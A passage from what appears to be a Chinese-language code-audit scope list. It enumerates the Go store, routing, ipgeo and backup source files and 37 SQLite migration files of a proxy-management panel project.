- `status_page.go`, `status_page_html.go`, `settings.go`, `auth_totp.go`, `backup.go`, `backup_remote.go`, `ipgeo.go`, `ip_lookup.go`

### 3. `internal/master/store/`（25 个目标文件 + 迁移交叉核验文件）
- `subscriptions.go`, `sub_security.go`, `sub_fetch_ips.go`
- `relay.go`, `relay_chain.go`, `relay_chain_cascade.go`, `relay_sync.go`, `forwards.go`, `forwards_ports.go`, `forwards_traffic.go`, `routing.go`, `routing_nodes.go`, `routing_sets.go`, `config_history.go`, `config_history_snapshots.go`
- `ip_lists.go`, `ip_blocks.go`, `ip_blocks_settings.go`, `ip_blocks_v2.go`, `port_guard.go`, `upgrades.go`
- `status_page.go`, `admins.go`, `backup.go`, `store.go`
- （迁移索引/外键交叉核验额外阅读：`access_rules.go`, `alerts.go`, `audit.go`, `certificates.go`, `events.go`, `inbounds.go`, `inbounds_write.go`, `node_quota.go`, `node_quota_report.go`, `nodes.go`, `nodes_update.go`, `online_ip.go`, `plans.go`, `probes.go`, `sessions.go`, `traffic.go`, `traffic_dimensions*.go`, `traffic_query.go`, `user_plans*.go`, `user_portal.go`, `user_ports.go`, `users.go`, `xhttp_split.go`）

### 4. `internal/master/{ipgeo,routing,updatecheck,releasesync}/`（11 个）
- `ipgeo/`: `asn.go`, `flag.go`, `geo.go`, `update.go`, `xdb.go`
- `routing/`: `crypto.go`, `geodata.go`, `warp.go`, `warp_manager.go`
- `updatecheck/updatecheck.go`
- `releasesync/sync.go`

### 5. `migrations/sqlite/`（全部 37 个）
- `00001_init.sql`, `00002_m4b.sql`, `00003_vless_unify.sql`, `00004_user_ports.sql`, `00006_forwards.sql`, `00008_admin_totp.sql`, `00009_probes.sql`, `00010_relay_entries.sql`, `00011_certificates.sql`, `00012_agent_upgrades.sql`, `00013_subscriptions.sql`, `00014_routing_outbounds.sql`, `00017_xhttp_splits.sql`, `00020_plans.sql`, `00021_server_quota.sql`, `00022_traffic_dimensions.sql`, `00023_sub_security.sql`, `00024_indexes.sql`, `00025_node_selfconfig.sql`, `00026_relay_port_span.sql`, `00027_inbound_name.sql`, `00028_forward_chain.sql`, `00029_drop_sub_short_codes.sql`, `00030_user_portal.sql`, `00031_alerts.sql`, `00032_config_history.sql`, `00033_online_ip_limit.sql`, `00034_access_rules.sql`, `00035_shadowtls.sql`, `00036_node_region.sql`, `00037_sub_fetch_ips.sql`, `00038_audit_indexes.sql`, `00039_ip_blocks.sql`, `00040_ip_block_v2.sql`, `00041_ip_lists.sql`, `00042_port_guard.sql`, `00043_alert_dedup_index.sql`

### 6. 辅助核验文件
- `internal/master/auth/{ratelimit,totp_service}.go`
- `internal/master/backup/{remote,remote_ops,remote_s3,remote_webdav,backup_restore}.go`
- `internal/master/configbuild/routing.go`
- `internal/master/iplist/{fetch,storage}.go`
- `internal/master/hub/v9b_online_ip.go`
